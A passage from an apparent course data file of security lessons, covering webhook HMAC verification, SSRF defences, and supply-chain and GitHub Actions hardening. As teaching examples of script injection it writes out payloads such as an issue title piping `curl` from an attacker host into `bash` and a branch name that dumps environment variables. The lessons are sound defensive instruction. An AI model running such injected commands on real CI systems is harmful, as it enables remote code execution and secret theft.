        'You can explain why checking DNS and then calling `fetch(url)` separately is not enough.',
      ],
    },
    successChecklist: [
      'I can write an allowlist validator that rejects unknown fields and takes identity from the session.',
      'My webhook receiver uses HMAC over the raw body plus timestamp, timingSafeEqual, a 5-minute tolerance and idempotent processing, with tests for tampering, old timestamps and replay.',
      'My SSRF guard checks every resolved address, connects to the checked address, and re-validates redirects.',
      'I tested both features with curl and saw the blocked cases fail closed with a generic message.',
      'I can name the rate-limit key (user, IP, resource) I would use for login, review submission and link previews in NearBrew.',
    ],
    questions: [
      {
        question:
          'Your webhook handler uses `express.json()` and then verifies `HMAC(secret, t + "." + JSON.stringify(req.body))`. It works in tests but some real deliveries fail verification. Why, and what else is wrong with this approach?',
        answer:
          'The sender signed the exact bytes it sent, and `JSON.stringify` of the parsed object can produce different bytes: different whitespace, escaped characters such as `\\u00e9` vs a literal character, or number formatting. So legitimate payloads fail at random. The fix is to capture the raw body on that route (for example `express.raw`) and verify those bytes before parsing. There is also a design problem: parsing before verifying means unauthenticated input reaches the JSON parser and possibly other middleware, so verification should be the first thing that touches the body, with a size cap in front of it. Finally, check that the comparison is timing-safe and that replays are handled by the timestamp tolerance plus an idempotency record keyed on the event id.',
      },
      {
        question:
          'A teammate\'s SSRF fix for NearBrew\'s "photo by URL" feature does `const { address } = await dns.promises.lookup(host); if (isPrivate(address)) throw ...; await fetch(url);`. Name two ways an attacker gets around it.',
        answer:
          'First, DNS rebinding: `fetch` does its own DNS lookup after the check, so an attacker-controlled domain with a very short TTL can answer with a public IP for the check and `169.254.169.254` or `127.0.0.1` for the real connection. The fix is to connect to the address you validated, for example with a custom `lookup` on the HTTP agent. Second, redirects: `fetch` follows redirects by default, so a public URL that returns `302 Location: http://169.254.169.254/...` goes straight past the check; use `redirect: "manual"` and re-validate every hop. Other gaps: `lookup` without `{ all: true }` checks only one of several A/AAAA records, and IPv4-mapped IPv6 like `::ffff:127.0.0.1` gets through if `isPrivate` only handles dotted IPv4.',
      },
      {
        question:
          'A booking platform API has `PATCH /api/bookings/:id` that does `db.bookings.update(req.params.id, req.body)` after checking that the booking belongs to the user. What can go wrong, and how do you fix it at the boundary?',
        answer:
          'The ownership check is good, but the body is copied straight into the model, so a user can set any column on their own booking: `status: "confirmed"` without paying, `depositPaidCents`, `priceCents: 0`, or even `userId` to move the booking to another account. That is mass assignment. The fix is a schema for this endpoint that allowlists only the fields a customer may change (perhaps `partySize` within limits and `notes` up to a length), rejects unknown keys with a 400, and builds the update object from those fields only. State changes such as confirmation should go through dedicated operations driven by trusted events, like the signed payment webhook, rather than a generic PATCH.',
      },
    ],
    explainPrompt:
      'Explain to an interviewer how you would design NearBrew\'s "preview a link in a review" feature and its payment webhook so they are safe against hostile input. Cover validation, SSRF and webhook signatures, and say what you would test.',
    rubric: [
      'Frames everything around the trust boundary and validation by allowlist, with size limits.',
      'Explains HMAC over the raw body plus timestamp, timing-safe comparison, replay tolerance and idempotent processing, and why each is needed.',
      'Explains SSRF including the metadata IP, and the resolve-then-connect and redirect re-validation requirements.',
      'Mentions abuse controls (rate limits on expensive fetches) and generic error responses.',
      'Names concrete tests, including deny and replay cases.',
    ],
    referenceExplanation:
      "I'd start from the trust boundary. Anything in a request is attacker-controlled until it's validated, so each endpoint gets an allowlist schema: known keys only, typed fields, length limits, and a body size cap before parsing. Identity fields like `authorId` come from the session, never from the body, which closes off mass assignment. For the payment webhook, the provider signs `timestamp.rawBody` with HMAC-SHA256 using a shared secret. I verify the raw bytes before parsing, compare with `crypto.timingSafeEqual` so the comparison doesn't leak timing, and reject timestamps more than five minutes old so a captured request can't be replayed later. Signatures don't stop duplicates, and providers retry, so I record each event id under a unique constraint in the same transaction as confirming the booking. Duplicates get a 200 and no second side effect. Link previews are an SSRF risk because our server can reach things the user can't, like loopback admin ports, internal services, and the cloud metadata endpoint at 169.254.169.254. I allow only http and https on 80 and 443, parse with the URL parser so encoded IPs get normalised, block private, loopback, link-local and IPv4-mapped ranges, and do that check inside the connection's DNS lookup so the address I check is the address I connect to. That defeats DNS rebinding. I follow redirects manually and re-check each hop, cap response time and size, return one generic error, and rate-limit previews per user because each one costs a fetch. If possible, the fetcher also runs with egress rules that block internal networks. For tests: tampered body, stale timestamp, replay, metadata IP, decimal-encoded loopback, a redirect to an internal address, and a hostname that resolves internally.",
    stretch: {
      title: 'Secret rotation and egress isolation',
      description:
        'Extend `verify` to accept an array of secrets so you can rotate the webhook secret with zero downtime, and add a test that both old and new signatures pass during the overlap. Then run `preview.mjs` in a Docker container on a user-defined network with no route to your other containers (or with an iptables/nftables rule dropping traffic to private ranges) and show that, even with the code guard removed, the metadata-style request fails at the network layer.',
    },
    lightTask:
      'In 30 minutes: implement and test only `verify()` from the webhook starter (valid, tampered body, old timestamp, malformed header) using `node --test`, then write three sentences on why the HMAC must cover the timestamp and why duplicates still need idempotent handling.',
    intensiveExtras: [
      'Rewrite the review validator with Zod (or Valibot) and compare the error messages and the amount of code with the hand-written version; keep unknown-key rejection (`.strict()` in Zod).',
      'Add per-user and per-IP token buckets (from week 38) to the preview endpoint and a tighter global budget, and test that the 11th preview in a minute gets a 429 with `Retry-After`.',
      'Replace the in-memory seen-event store with a SQLite or Postgres table that has a unique constraint on `event_id`, and make the insert and the booking confirmation one transaction.',
      'Write the outbound side: NearBrew sends webhooks to partner-supplied URLs. Reuse the SSRF guard and add HMAC signing, retries with backoff and jitter (week 34), and a dead-letter state.',
    ],
    minutes: { learn: 30, practice: 60, explain: 30 },
    competencies: ['security', 'api-design', 'backend-services'],
    depth: 'detailed',
  },

  // ---------------------------------------------------------------------------
  // S7 — Supply chain and CI/CD security
  // ---------------------------------------------------------------------------
  {
    week: 7,
    module: 'security',
    slug: 'security-supply-chain-ci-cd',
    title: 'Supply chain and CI/CD security',
    track: 'security',
    secondaryTracks: ['senior'],
    topics: [
      'dependency risk',
      'typosquatting',
      'compromised maintainers',
      'install scripts',
      'lockfiles',
      'npm ci',
      'npm audit',
      'Dependabot',
      'Renovate',
      'SBOM',
      'GitHub Actions permissions',
      'pinning actions to SHAs',
      'pull_request_target',
      'script injection',
      'secrets and forks',
      'OIDC',
      'OpenSSF Scorecard',
    ],
    objective:
      'By the end you can assess the dependency and CI/CD risk of a real repository, read npm audit output critically, and harden a GitHub Actions workflow with least-privilege permissions, pinned actions and safe handling of untrusted input.',
    whyItMatters:
      'Your app runs a great deal of code you never wrote: hundreds of transitive npm packages, which can run scripts on your laptop and in CI at install time, and third-party GitHub Actions that run with your repository token. Attackers have repeatedly gone after this layer by publishing look-alike packages, taking over maintainer accounts and moving action tags, because one compromised package reaches thousands of downstream apps. The deploy pipeline is also the most privileged thing most teams own.',
    explanation: [
      'Count what you trust. `npm ls --all | wc -l` on this repo prints several hundred lines for a dozen direct dependencies; each line is code written by someone you have never met, any of whom could publish a new version tomorrow. The main threats are: **typosquatting** (`expres`, `reactt-dom`, or names that look like an official scope); **compromised maintainers** (a stolen npm token or phished account publishes a malicious patch release of a popular package); **malicious new maintainers** (someone helpful takes over an abandoned package); and **dependency confusion** (a public package with the same name as your private internal one wins resolution). The common payload steals what is in reach: environment variables, `~/.npmrc` tokens, SSH keys, cloud credentials, and CI secrets.',
      '**Install scripts** are the reason a dependency does not even need to be imported to hurt you: npm runs `preinstall`, `install` and `postinstall` scripts of every package in the tree during `npm install`, with your user\'s permissions. (`prepare` is not run for packages installed from the registry; it runs for git dependencies and your own package.) Some packages legitimately need them: `esbuild` downloads its platform binary, and native modules compile. You can list them (`npm query ":attr(scripts, [postinstall])"` in recent npm, or a small script over `node_modules`), run `npm ci --ignore-scripts` in jobs that do not need them, and treat a new dependency that adds an install script as a review event. Some newer package managers go further and run dependency install scripts only for packages you explicitly approve.',
      '**Lockfiles** turn "whatever version matches `^13.0.0` today" into an exact, integrity-checked tree. `package-lock.json` records the resolved version, the tarball URL and a `sha512` integrity hash for every package. `npm ci` installs exactly that, fails if `package.json` and the lockfile disagree, and never rewrites the lockfile, which is why CI must use `npm ci` and not `npm install`. A lockfile does not protect you from a malicious version you have already locked in, but it makes changes visible: every dependency change arrives as a lockfile diff in a PR, and a diff that changes `resolved` URLs to an unfamiliar registry, or adds 40 packages for a one-line feature, deserves questions.',
      '`npm audit` compares your tree to an advisory database. Read it critically: it is **noisy**, because it reports vulnerabilities in build tools and test runners that never ship to users, ReDoS advisories in code paths you do not reach, and issues fixable only by a major upgrade. `npm audit --omit=dev` narrows it to production dependencies, which for a static site means what ends up in the bundle. Triage each advisory with three questions: does this code run in production or only at build time; is the vulnerable function reachable with attacker input; and what does the fix cost. `npm audit fix --force` will happily apply breaking major upgrades, so do not run it blindly. A CI gate like `npm audit --audit-level=high --omit=dev` is reasonable; failing every build on every moderate dev-dependency advisory teaches the team to ignore the tool.',
      'Keep dependencies **fresh and few**. **Dependabot** (built into GitHub, configured with `.github/dependabot.yml`) and **Renovate** open PRs for updates; grouping minor and patch updates into one weekly PR keeps the noise bearable, and your CI tests (week 35) are what make merging them safe. Small, frequent updates are cheaper than a yearly "upgrade everything" project, and security patches arrive as a one-line bump instead of a migration. The best dependency is the one you do not add: for a 20-line helper, writing it is often cheaper than taking on a package and its transitive tree. An **SBOM** (software bill of materials, in formats such as CycloneDX or SPDX; `npm sbom` generates one in recent npm) is the machine-readable list of everything you ship, which lets you answer "are we affected by this new advisory?" in minutes across many services.',
      'GitHub Actions is your most privileged automation. Each job gets a `GITHUB_TOKEN` whose scopes come from `permissions:`; set a restrictive top-level default (`contents: read`) and grant more **per job**, only to the job that needs it. A useful rule: a job that runs third-party code (installs, tests, PR code) should not also hold write scopes or `id-token: write`. Third-party actions are referenced by tag (`actions/checkout@v4`), but tags are mutable: whoever controls the action repository (or an attacker who compromises it) can move `v4` to new code, and your next run executes it with your token and secrets. **Pinning to a full commit SHA** (`uses: owner/action@<40-char-sha> # v4.2.2`) makes the reference immutable; Dependabot\'s `github-actions` ecosystem keeps pinned SHAs updated and refreshes the version comment.',
      '**Script injection** is the CI version of SQL injection. `${{ ... }}` expressions are substituted into the `run:` script text before the shell runs it, so `run: echo "${{ github.event.issue.title }}"` with a title like `"; curl evil | bash; echo "` executes the attacker\'s command. Issue titles and bodies, PR titles, branch names (`github.head_ref`), commit messages and review comments are all attacker-controlled. Pass them through `env:` and reference `$TITLE` in the script, where the shell treats it as data. **`pull_request_target`** is the other classic trap: it runs in the context of the base repository, with secrets and a write-capable token, for PRs from forks. That is safe only if the workflow never checks out and runs the PR\'s code. Checking out `github.event.pull_request.head.sha` and running `npm ci` hands your secrets to anyone who opens a PR. Plain `pull_request` from a fork gets a read-only token and no secrets, which is the safe default.',
      'Long-lived cloud keys stored as repository secrets are the last big risk: they are valid until someone remembers to rotate them, and anyone who exfiltrates them can use them from anywhere. **OIDC** replaces them: with `id-token: write`, the job requests a short-lived signed token from GitHub describing the repository, branch and environment; your cloud provider (AWS, GCP, Azure, and others) is configured to trust only tokens with matching claims and exchanges them for credentials that expire in minutes. Protected **environments** with required reviewers and branch rules add a human gate before production. This repo already deploys this way: `actions/deploy-pages` uses `id-token: write` rather than a stored deploy key, and its workflow sets a top-level `permissions:` block, so it is a good starting point to review, not a disaster.',
      'Review this repo\'s `.github/workflows/deploy.yml` with that checklist and you will find it is mostly right: least-privilege top-level permissions, no secrets, `npm ci`, deploy skipped on pull requests, and no user-controlled values inside `run:` (`${{ github.event.repository.name }}` goes through `env:` and is the repository name anyway). The gaps are typical. `pages: write` and `id-token: write` are granted at the top level, so the build job, which runs `npm ci` with three packages\' install scripts plus all of the test and build tooling, holds them too, when only the deploy job needs them. Actions are pinned to tags rather than SHAs. There are no `timeout-minutes`, and `actions/checkout` leaves its token in `.git/config` for later steps. Tools like **OpenSSF Scorecard** automate exactly this kind of check (pinned dependencies, token permissions, branch protection, dangerous workflow patterns) and are worth running on any repository you own.',
    ],
    examples: [
      {
        language: 'yaml',
        title: 'Script injection and pull_request_target: the dangerous patterns and the safe one',
        code: "# VULNERABLE: an attacker opens an issue titled\n#   x\"; curl -s https://evil.example/x.sh | bash; echo \"\n# ${{ }} is substituted into the script text BEFORE bash runs, so the title becomes code.\non:\n  issues:\n    types: [opened]\njobs:\n  triage:\n    runs-on: ubuntu-latest\n    steps:\n      - run: echo \"New issue: ${{ github.event.issue.title }}\"\n\n# SAFE: pass untrusted values through an environment variable; bash treats it as data.\n#     - run: echo \"New issue: $TITLE\"\n#       env:\n#         TITLE: ${{ github.event.issue.title }}\n\n# DANGEROUS COMBINATION: pull_request_target runs with the BASE repo's secrets and a\n# write-capable token, and this checks out and executes the fork's code.\n#   on: pull_request_target\n#   steps:\n#     - uses: actions/checkout@<sha>\n#       with: { ref: \"${{ github.event.pull_request.head.sha }}\" }\n#     - run: npm ci && npm test      # attacker's package.json scripts run with your secrets",
      },
      {
        language: 'yaml',
        title: 'OIDC instead of long-lived cloud keys (placeholders, not real values)',
        code: "# Long-lived key (avoid): a static cloud credential stored as a repo secret, valid until\n# someone remembers to rotate it, usable from anywhere if it leaks.\n#   env:\n#     AWS_ACCESS_KEY_ID: ${{ secrets.AWS_ACCESS_KEY_ID }}\n#     AWS_SECRET_ACCESS_KEY: ${{ secrets.AWS_SECRET_ACCESS_KEY }}\n\n# OIDC (prefer): the job asks GitHub for a short-lived signed token; the cloud provider\n# trusts tokens whose claims match (repo, branch, environment) and exchanges it for\n# credentials that expire in minutes. Nothing long-lived to steal.\npermissions:\n  contents: read\n  id-token: write          # required to request the OIDC token\njobs:\n  deploy:\n    runs-on: ubuntu-latest\n    environment: production  # cloud-side trust policy can require this environment\n    steps:\n      - uses: aws-actions/configure-aws-credentials@<sha-for-v4> # v4.x.y\n        with:\n          role-to-assume: arn:aws:iam::<account-id>:role/nearbrew-deploy\n          aws-region: eu-west-2\n# This repo already does the same thing for Pages: deploy-pages uses `id-token: write`\n# instead of a stored deploy key.",
      },
      {
        language: 'js',
        title: 'install-scripts.mjs: list packages that run code at install time',
        code: "// install-scripts.mjs \u2014 list every installed package that runs code at install time.\n// Usage (from the repo root): node path/to/install-scripts.mjs\nimport { readdirSync, readFileSync, existsSync } from 'node:fs';\nimport { join } from 'node:path';\n\n// 'prepare' is ignored: npm does not run it for packages installed from the registry.\nconst HOOKS = ['preinstall', 'install', 'postinstall'];\nconst found = [];\n\nfunction visit(dir) {\n  if (!existsSync(dir)) return;\n  for (const entry of readdirSync(dir, { withFileTypes: true })) {\n    if (!entry.isDirectory() || entry.name.startsWith('.')) continue;\n    const pkgDir = join(dir, entry.name);\n    if (entry.name.startsWith('@')) { visit(pkgDir); continue; } // scope folder\n    const manifest = join(pkgDir, 'package.json');\n    if (existsSync(manifest)) {\n      const pkg = JSON.parse(readFileSync(manifest, 'utf8'));\n      const scripts = pkg.scripts ?? {};\n      const hooks = HOOKS.filter((h) => scripts[h]);\n      // node-gyp packages run an implicit install when binding.gyp exists.\n      if (existsSync(join(pkgDir, 'binding.gyp')) && !scripts.install) hooks.push('install (implicit node-gyp)');\n      if (hooks.length) found.push({ name: `${pkg.name}@${pkg.version}`, hooks: hooks.map((h) => `${h}: ${scripts[h] ?? 'node-gyp rebuild'}`) });\n    }\n    visit(join(pkgDir, 'node_modules')); // nested copies\n  }\n}\n\nvisit(join(process.cwd(), 'node_modules'));\nfor (const f of found) console.log(f.name, '\\n   ', f.hooks.join('\\n    '));\nconsole.log(`\\n${found.length} packages with install-time scripts`);",
      },
    ],
    keyTakeaways: [
      'Every transitive dependency is code you trust; install scripts run it before you import anything.',
      'Commit the lockfile, use `npm ci` in CI, and treat lockfile diffs as reviewable code.',
      'Triage `npm audit`: production reachability first, `--omit=dev`, never `audit fix --force` blindly.',
      'Workflow permissions: read-only by default, write scopes only on the job that needs them, never on jobs that run PR or third-party code.',
      'Pin third-party actions to full commit SHAs and let Dependabot update them.',
      'Never put `${{ github.event.* }}` inside `run:`; avoid running PR code under `pull_request_target`; prefer OIDC to stored cloud keys.',
    ],
    prerequisites: [
      'Week 20 (code review), week 35 (testing strategy), week 43 (web security)',
      'Lesson S1 (threat modelling) of this module',
      'This repo cloned with `npm ci` run once; Node 22',
    ],
    prerequisiteWeeks: [20, 35, 43],
    resources: [
      {
        title: 'GitHub Docs: Security hardening for GitHub Actions',
        url: 'https://docs.github.com/en/actions/security-for-github-actions/security-guides/security-hardening-for-github-actions',
        kind: 'docs',
        note: 'Read the sections on script injection, using third-party actions (pinning to a full-length commit SHA), and GITHUB_TOKEN permissions. If the path has moved, search the GitHub docs for "security hardening for GitHub Actions".',
        minutes: 12,
        verify: true,
      },
      {
        title: 'GitHub Security Lab: Keeping your GitHub Actions and workflows secure: Preventing pwn requests',
        url: 'https://securitylab.github.com/research/github-actions-preventing-pwn-requests/',
        kind: 'article',
        note: 'Read for the pull_request_target explanation and the safe two-workflow pattern.',
        minutes: 8,
        verify: true,
      },
      {
        title: 'npm Docs: npm ci',
        url: 'https://docs.npmjs.com/cli/v10/commands/npm-ci',
        kind: 'docs',
        note: 'Read how `npm ci` differs from `npm install` and the `--ignore-scripts` option.',
        minutes: 3,
        verify: true,
      },
      {
        title: 'GitHub Docs: Dependabot options reference (dependabot.yml)',
        url: 'https://docs.github.com/en/code-security/dependabot/dependabot-version-updates/configuration-options-for-the-dependabot.yml-file',
        kind: 'docs',
        note: 'Look up `package-ecosystem`, `schedule`, and `groups` while writing your dependabot.yml.',
        minutes: 4,
        verify: true,
      },
      {
        title: 'OpenSSF Scorecard',
        url: 'https://github.com/ossf/scorecard',
        kind: 'tool',
        note: 'Read the list of checks (Pinned-Dependencies, Token-Permissions, Dangerous-Workflow) to see which ones this repo would fail.',
        minutes: 5,
        verify: true,
      },
    ],
    exercise: {
      title: 'Supply-chain and CI audit of EngineerOS, with a hardened workflow and Dependabot',
      scenario:
        'EngineerOS (this repo) is built and deployed to GitHub Pages by `.github/workflows/deploy.yml` on every push to main. Before you start applying the same patterns to NearBrew\'s mobile and API pipelines, audit this smaller repository end to end: what it depends on, what runs at install time, what the audit tool says and whether it matters, and how much power its CI jobs hold.',
      setup: [
        'From the repo root, run `npm ci` once so `node_modules` matches the lockfile.',
        'Have a text file open for your audit notes: one section per step below.',
      ],
      steps: [
        'Size the tree: run `npm ls --depth=0` and `npm ls --all | wc -l`. Write down the number of direct dependencies, the approximate total, and which direct dependency pulls in the most (try `npm ls --all firebase | wc -l`).',
        'Find install-time code. Try `npm query ":attr(scripts, [postinstall])"` (supported in recent npm; check `npm help query` if it errors) and also run the `install-scripts.mjs` example from the repo root (`node /path/to/install-scripts.mjs`). For each package listed, write one line on why it needs the script (open its `package.json` and the script file in `node_modules`).',
        'Run `npm audit` and then `npm audit --omit=dev`. For each production advisory, decide: is the affected code in the shipped bundle, is the vulnerable path reachable in this app (a static SPA with client-side routing), and what fix is available (patch, minor, major). Record a decision per advisory: fix now, fix with the next update, or accept with a reason. Do not run `npm audit fix --force`.',
        'Read `package-lock.json` for one package (search for `"node_modules/react"`) and identify `version`, `resolved` and `integrity`. Explain in one sentence what `npm ci` would do if that integrity hash did not match the downloaded tarball.',
        'Review `.github/workflows/deploy.yml` against the CI checklist starter. For each item, write pass, fail or n/a with the line number. You should find at least: powerful permissions granted to the build job, tag-pinned actions, missing timeouts, and checkout credentials persisted.',
        'Write `deploy.hardened.yml` yourself, then compare with the starter. Look up each action\'s SHA instead of inventing one: open the action\'s repository on GitHub, go to Releases or Tags, pick the release, and copy the full 40-character commit SHA; or run `git ls-remote --tags https://github.com/actions/checkout` and take the commit for the tag (for annotated tags, the line ending in `^{}` is the commit). Replace each `<sha-for-vN>` placeholder and keep the `# vX.Y.Z` comment.',
        'Add `.github/dependabot.yml` from the starter (npm, grouped minor and patch, weekly; plus `github-actions` so pinned SHAs stay current). Validate the YAML before pushing: use your editor\'s YAML support, or `python3 -c "import sys, yaml; yaml.safe_load(open(sys.argv[1])); print(\'ok\')" .github/dependabot.yml` if PyYAML is installed. After pushing, GitHub reports configuration errors for the file in the repository\'s Dependabot settings.',
        'Write a script-injection test case on paper: add a hypothetical step `run: echo "Deploying ${{ github.head_ref }}"` to a `pull_request` workflow and explain what a branch named `x";env|base64;echo"` would do, then rewrite it safely with `env:`.',
        'Summarise your audit as five prioritised findings (title, severity, fix) for this repo. Keep them; lesson S8 reuses them in the capstone review.',
      ],
      starter: [
        { language: 'text', title: 'CI/CD review checklist', code: "GitHub Actions review checklist (apply to every workflow file)\n\n[ ] Triggers: which events run this? Any pull_request_target / workflow_run? Do they check out PR code?\n[ ] Permissions: is there a top-level `permissions:` block? Is each job given only what it needs?\n[ ] Do jobs that run third-party code (npm ci, tests, PR code) hold write scopes or id-token: write?\n[ ] Every `uses:` pinned to a full 40-char commit SHA (with a `# vX.Y.Z` comment)? Who publishes each action?\n[ ] Any `${{ github.event.* }}`, `${{ github.head_ref }}` or other user-controlled value inside `run:`?\n[ ] Secrets: which steps can see them? Are they exposed to PRs from forks? Echoed into logs?\n[ ] Checkout: `persist-credentials: false` when later steps don't need to push?\n[ ] Deploy: limited to the default branch / a protected environment with required reviewers?\n[ ] Cloud credentials: OIDC instead of stored long-lived keys?\n[ ] Caches/artifacts: could a PR run poison a cache that the deploy job later restores?\n[ ] timeout-minutes set so a hung or hijacked job cannot run for 6 hours?" },
        { language: 'yaml', title: 'deploy.hardened.yml (replace every <sha-for-vN> with a real looked-up SHA)', code: "name: Deploy to GitHub Pages\n\non:\n  push:\n    branches: [main]\n  pull_request:\n    branches: [main]\n  workflow_dispatch:\n\n# Default for every job: read-only. Jobs opt in to more.\npermissions:\n  contents: read\n\nconcurrency:\n  group: pages-${{ github.ref }}\n  cancel-in-progress: false\n\njobs:\n  build:\n    name: Check and build\n    runs-on: ubuntu-latest\n    timeout-minutes: 15\n    # This job runs npm ci (third-party install scripts) and PR code, so it gets\n    # NO pages or id-token permission.\n    permissions:\n      contents: read\n    steps:\n      - name: Checkout\n        # Replace each placeholder with the full 40-character commit SHA of the tag.\n        uses: actions/checkout@<sha-for-v4> # v4.x.y\n        with:\n          persist-credentials: false # don't leave the token in .git/config for later steps\n\n      - name: Set up Node.js\n        uses: actions/setup-node@<sha-for-v4> # v4.x.y\n        with:\n          node-version: 22\n          cache: npm\n\n      - name: Install dependencies\n        run: npm ci\n\n      - name: Type check\n        run: npm run typecheck\n\n      - name: Lint\n        run: npm run lint\n\n      - name: Test\n        run: npm test\n\n      - name: Build\n        run: npm run build\n        env:\n          VITE_BASE: /${{ github.event.repository.name }}/\n\n      - name: Upload Pages artifact\n        if: github.event_name != 'pull_request'\n        uses: actions/upload-pages-artifact@<sha-for-v3> # v3.x.y\n        with:\n          path: dist\n\n  deploy:\n    name: Deploy\n    if: github.event_name != 'pull_request' && github.ref == 'refs/heads/main'\n    needs: build\n    runs-on: ubuntu-latest\n    timeout-minutes: 10\n    # Only the job that runs no repository code gets the powerful permissions.\n    permissions:\n      pages: write\n      id-token: write\n    environment:\n      name: github-pages\n      url: ${{ steps.deployment.outputs.page_url }}\n    steps:\n      - name: Deploy to GitHub Pages\n        id: deployment\n        uses: actions/deploy-pages@<sha-for-v4> # v4.x.y" },
        { language: 'yaml', title: '.github/dependabot.yml', code: "version: 2\nupdates:\n  - package-ecosystem: \"npm\"\n    directory: \"/\"\n    schedule:\n      interval: \"weekly\"\n    open-pull-requests-limit: 5\n    groups:\n      dev-dependencies:\n        dependency-type: \"development\"\n        update-types: [\"minor\", \"patch\"]\n      production-dependencies:\n        dependency-type: \"production\"\n        update-types: [\"minor\", \"patch\"]\n\n  # Keeps SHA-pinned actions up to date: Dependabot bumps the SHA and the version comment.\n  - package-ecosystem: \"github-actions\"\n    directory: \"/\"\n    schedule:\n      interval: \"weekly\"" },
      ],
      expected: [
        'A tree of several hundred packages from around 30 direct dependencies, most of it dev tooling (ESLint, Vitest, jsdom, Vite) plus Firebase.',
        'Three packages with registry install scripts at the time of writing: `esbuild` (downloads its platform binary), `protobufjs` and `@firebase/util` (both via Firebase). Your list may differ as versions change.',
        '`npm audit` reports a mixture of dev-only and production advisories; with `--omit=dev` the list is shorter, and some entries need careful reachability analysis for a client-only SPA.',
        'A hardened workflow where only `deploy` has `pages: write` and `id-token: write`, every `uses:` is a full SHA with a version comment, and checkout uses `persist-credentials: false`.',
      ],
      hints: [
        'If `npm query` errors, your npm is older than the feature; the Node script gives the same answer.',
        '`npm explain <package>` (alias `npm why`) shows why a transitive package is in your tree.',
        'Job-level `permissions:` replaces the top-level block for that job entirely; it does not merge. A job with `permissions: { pages: write }` has no `contents: read` unless you list it.',
        'When reviewing `${{ }}` usage, `env:` values and `with:` inputs are not shell-interpreted by the runner; the danger is interpolation into `run:` script text (and into `script:` for actions like github-script).',
      ],
      verification: [
        'Your notes list every install-script package with a reason, and every production audit advisory with a decision.',
        'Your hardened workflow has no placeholder SHAs left, and every SHA was copied from GitHub, not typed from memory.',
        'Your `dependabot.yml` parses as YAML and covers both `npm` and `github-actions`.',
        'Optionally, push the hardened workflow on a branch of your fork and confirm the PR run builds and the deploy job is skipped.',
      ],
    },
    successChecklist: [
      'I know roughly how many packages this repo trusts and which ones run code at install time.',
      'I triaged `npm audit` output by production reachability instead of fixing or ignoring it wholesale.',
      'I wrote a workflow where write scopes live only on the deploy job and all actions are SHA-pinned with real, looked-up SHAs.',
      'I added a valid `dependabot.yml` covering npm and GitHub Actions.',
      'I can explain script injection via `${{ }}` and why `pull_request_target` plus checking out PR code is dangerous.',
      'I can explain why OIDC is better than a stored long-lived cloud key.',
    ],
    questions: [
      {
        question:
          'Your NearBrew API repo\'s CI fails because `npm audit` reports a high-severity ReDoS in a package used only by your test runner. A teammate proposes `npm audit fix --force`. What do you do?',
        answer:
          'First check what `--force` would change: it may jump the test runner a major version, and that can break the suite for no security gain. A ReDoS in a test-only dependency is reachable only if attacker-controlled input reaches that regex during tests, which it does not, so the realistic risk is close to zero. I would let the update flow through normal Dependabot or Renovate PRs, or add a targeted `overrides` entry if a patched transitive version exists. I would also change the CI gate to `npm audit --omit=dev --audit-level=high` so it fails on production risk, and keep a periodic review of dev advisories. The goal is a signal the team trusts, not a red build everyone learns to bypass.',
      },
      {
        question:
          'Why does pinning `actions/checkout@v4` to a commit SHA improve security, and what new problem does it create? How do you handle that problem?',
        answer:
          'A tag like `v4` is a mutable pointer; whoever controls that repository, or an attacker who compromises it, can move the tag to new code, and every workflow that references it will run that code with its token and secrets on the next run. A full 40-character commit SHA is immutable, so you run exactly the code you reviewed. The new problem is staleness: you stop receiving bug and security fixes automatically, and bare SHAs are unreadable. You handle that by keeping a `# v4.2.2` comment next to each pin and enabling Dependabot\'s `github-actions` ecosystem (or Renovate), which opens PRs that bump the SHA and the comment together, so updates are deliberate and reviewed.',
      },
      {
        question:
          'This repo\'s deploy workflow sets `permissions: contents: read, pages: write, id-token: write` at the top level. It has no secrets. Is there any real risk, and what would you change?',
        answer:
          'The risk is moderate and specific: top-level permissions apply to every job, so the build job, which runs `npm ci` (including packages\' install scripts) and the whole test and build toolchain, holds a token that can write to GitHub Pages and can request an OIDC token. A compromised dependency in the build job on a push to main could therefore publish arbitrary content to the site, or use the OIDC token against anything configured to trust this repository. On pull requests from forks GitHub already downgrades the token, which limits exposure there. I would set the top level to `contents: read`, give the build job only `contents: read`, and give `pages: write` and `id-token: write` only to the deploy job, which runs no repository code, plus pin actions to SHAs and add timeouts.',
      },
    ],
    explainPrompt:
      'Explain to your team in a 5-minute engineering-meeting slot why you want to change the NearBrew CI workflows: what supply-chain and CI risks they carry today, using this repo\'s audit as the worked example, and what three changes you propose first.',
    rubric: [
      'Describes the dependency threat concretely (typosquats, compromised maintainers, install scripts) without fear-mongering.',
      'Explains lockfiles and `npm ci`, and gives a sensible policy for `npm audit` noise.',
      'Explains job-level least privilege, SHA pinning plus automated updates, and script injection, using correct examples.',
      'Uses findings from the actual audit of this repo.',
      'Proposes a small, prioritised set of changes rather than a wish list.',
    ],
    referenceExplanation:
      "Most of what our apps run is code we didn't write. This small repo pulls in several hundred npm packages from about thirty direct dependencies, and three of them run scripts during `npm ci`, on our laptops and in CI. That's normal, but it means a typosquatted or hijacked package doesn't need to be imported to steal tokens. It only needs to be installed. Three things contain that risk. The lockfile and `npm ci` mean we install exactly the reviewed, hash-checked tree. Dependency changes show up as PR diffs. And we keep dependencies few and current with grouped weekly Dependabot PRs instead of yearly big-bang upgrades. On `npm audit`, I propose gating CI on high-severity production advisories with `--omit=dev`, and triaging the rest by asking whether the code ships and whether the vulnerable path is reachable, so the signal stays trustworthy. CI is the most privileged thing we own. This repo's workflow is already decent: read-only by default, no secrets, OIDC for deployment. But the build job inherits `pages: write` and `id-token: write` while running every dependency's install scripts, and the actions are pinned to mutable tags. So my first three changes are: one, move write scopes and `id-token` onto the deploy job only. Two, pin every third-party action to a full commit SHA with a version comment, and let Dependabot update them. Three, add a rule to the review checklist that `${{ github.event... }}` never appears inside `run:`, and that we never run PR code under `pull_request_target`. After that, I'd replace any long-lived cloud keys in NearBrew's pipelines with OIDC.",
    stretch: {
      title: 'Run OpenSSF Scorecard and generate an SBOM',
      description:
        'Run OpenSSF Scorecard against your fork of this repo (its README covers the CLI and Docker options; it needs a GitHub token with read access) and compare its Token-Permissions, Pinned-Dependencies and Dangerous-Workflow results before and after your hardened workflow. Then generate an SBOM with `npm sbom --sbom-format cyclonedx > sbom.json` (recent npm) and write a 10-line script that answers "do we ship package X at a version below Y?" from the SBOM alone.',
    },
    lightTask:
      'In 30 minutes: run `npm ls --all | wc -l`, `npm audit --omit=dev` and the install-script query on this repo, read `.github/workflows/deploy.yml`, and write three findings: which job holds permissions it does not need, which actions are not SHA-pinned, and which production advisory (if any) actually matters for a static SPA.',
    intensiveExtras: [
